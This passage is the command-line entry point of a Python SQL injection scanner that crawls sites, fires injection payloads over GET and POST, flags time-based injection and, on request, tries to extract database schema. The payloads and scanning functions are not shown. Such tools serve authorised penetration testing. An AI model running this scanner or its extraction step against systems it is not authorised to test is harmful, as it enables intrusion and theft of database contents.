    parser = argparse.ArgumentParser(
        description=(
            "SQL injection scanner with expanded payloads and parameter mutation. "
            "Use on authorized targets only."
        )
    )
    parser.add_argument("target", help="Target URL to scan")
    parser.add_argument("--method", choices=["GET", "POST"], default="GET", help="HTTP method to use")
    parser.add_argument("--methods", help="Comma-separated HTTP methods to scan, e.g. GET,POST. Overrides --method.")
    parser.add_argument("--params", nargs="*", help="Query parameters as key=value")
    parser.add_argument("--data", nargs="*", help="POST form data as key=value")
    parser.add_argument("--timeout", type=float, default=10.0, help="Request timeout in seconds")
    parser.add_argument("--delay-threshold", type=float, default=5.0, help="Delay threshold to flag time-based SQLi")
    parser.add_argument("--headers", nargs="*", help="Extra request headers as key=value")
    parser.add_argument("--proxy", help="Optional proxy, e.g. http://127.0.0.1:8080")
    parser.add_argument("--output", help="Optional JSON output file for findings")
    parser.add_argument("--table", action="store_true", help="Print findings in table format")
    parser.add_argument("--crawl", action="store_true", help="Collect same-domain site links and scan them")
    parser.add_argument("--crawl-depth", type=int, default=2, help="Maximum crawl depth for site links")
    parser.add_argument("--max-pages", type=int, default=30, help="Maximum number of pages to crawl")
    parser.add_argument("--request-delay", type=float, default=0.5, help="Seconds to wait between requests")
    parser.add_argument("--extract", action="store_true", help="Attempt schema extraction when injection is detected")
    args = parser.parse_args()

    target = args.target.strip()
    if not urllib.parse.urlparse(target).scheme:
        target = "https://" + target
    params = parse_key_value_pairs(args.params)
    data = parse_key_value_pairs(args.data)
    headers = format_headers(args.headers)
    session = build_request_session(args.proxy)

    if args.methods:
        methods = [m.strip().upper() for m in args.methods.split(",") if m.strip()]
        methods = [m for m in methods if m in {"GET", "POST"}]
        if not methods:
            raise ValueError("Invalid --methods value; use GET and/or POST")
    else:
        methods = [args.method]

    print(r"""
 $$$$$$\            $$\        $$\                                                $$\       
$$  __$$\           $$ |       $$ |                                               $$ |      
$$ /  $$ | $$$$$$$\ $$$$$$$\ $$$$$$\    $$$$$$\  $$$$$$\  $$\   $$\      $$$$$$$\ $$$$$$$\  
$$$$$$$$ |$$  _____|$$  __$$\\_$$  _|  $$  __$$\ \____$$\ $$ |  $$ |    $$  _____|$$  __$$\ 
$$  __$$ |\$$$$$$\  $$ |  $$ | $$ |    $$ |  \__|$$$$$$$ |$$ |  $$ |    \$$$$$$\  $$ |  $$ |
$$ |  $$ | \____$$\ $$ |  $$ | $$ |$$\ $$ |     $$  __$$ |$$ |  $$ |     \____$$\ $$ |  $$ |
$$ |  $$ |$$$$$$$  |$$ |  $$ | \$$$$  |$$ |     \$$$$$$$ |\$$$$$$$ |$$\ $$$$$$$  |$$ |  $$ |
\__|  \__|\_______/ \__|  \__|  \____/ \__|      \_______| \____$$ |\__|\_______/ \__|  \__|
                                                          $$\   $$ |                        
                                                          \$$$$$$  |                        
                                                           \______/                         

          @Objection
""")
    print()
    print(f"[*] Target: {target}")
    print(f"[*] Method: {args.method}")
    print(f"[*] GET params: {params}")
    print(f"[*] POST data: {data}")
    print(f"[*] Payloads: {len(SQLI_PAYLOADS)}")
    print(f"[*] Time threshold: {args.delay_threshold}s\n")

    results: List[ScannerResult] = []
    extracted: Optional[Dict[str, str]] = None
    if args.crawl:
        for method in methods:
            page_results, page_extracted = scan_site(
                session=session,
                target=target,
                method=method,
                data=data,
                headers=headers,
                timeout=args.timeout,
                threshold=args.delay_threshold,
                max_depth=args.crawl_depth,
                max_urls=args.max_pages,
                request_delay=args.request_delay,
                extract_on_find=args.extract,
                findings_file=args.output,
            )
            results.extend(page_results)
            if page_extracted:
                extracted = page_extracted
                break
    else:
        for method in methods:
            page_results, page_extracted = scan_parameters(
                session=session,
                method=method,
                url=target,
                params=params,
                data=data,
                headers=headers,
                timeout=args.timeout,
                threshold=args.delay_threshold,
                request_delay=args.request_delay,
                extract_on_find=args.extract,
                findings_file=args.output,
            )
            results.extend(page_results)
            if page_extracted:
                extracted = page_extracted
                break

    saved_output = print_results(results, args.output, args.table)

    if args.extract and results and not extracted and not args.crawl:
        print("\n[*] Attempting schema extraction on target URL...")
        extracted = attempt_schema_extraction(
            session=session,
            method=args.method,
            url=target,
            params=params,
            data=data,
            headers=headers,
            timeout=args.timeout,
            request_delay=args.request_delay,
        )
        if extracted:
            print("[+] Extraction results: ")
            for label, snippet in extracted.items():
                print(f"[+] Extracted {label}: {snippet}")
            if saved_output:
                schema_file = save_extraction_results(extracted, saved_output)
                print(f"[+] Extraction results saved to {schema_file}")
        else:
            print("[!] No schema snippets found. Try increasing --request-delay or scanning a more directly injectable endpoint.")


if __name__ == "__main__":
    main()
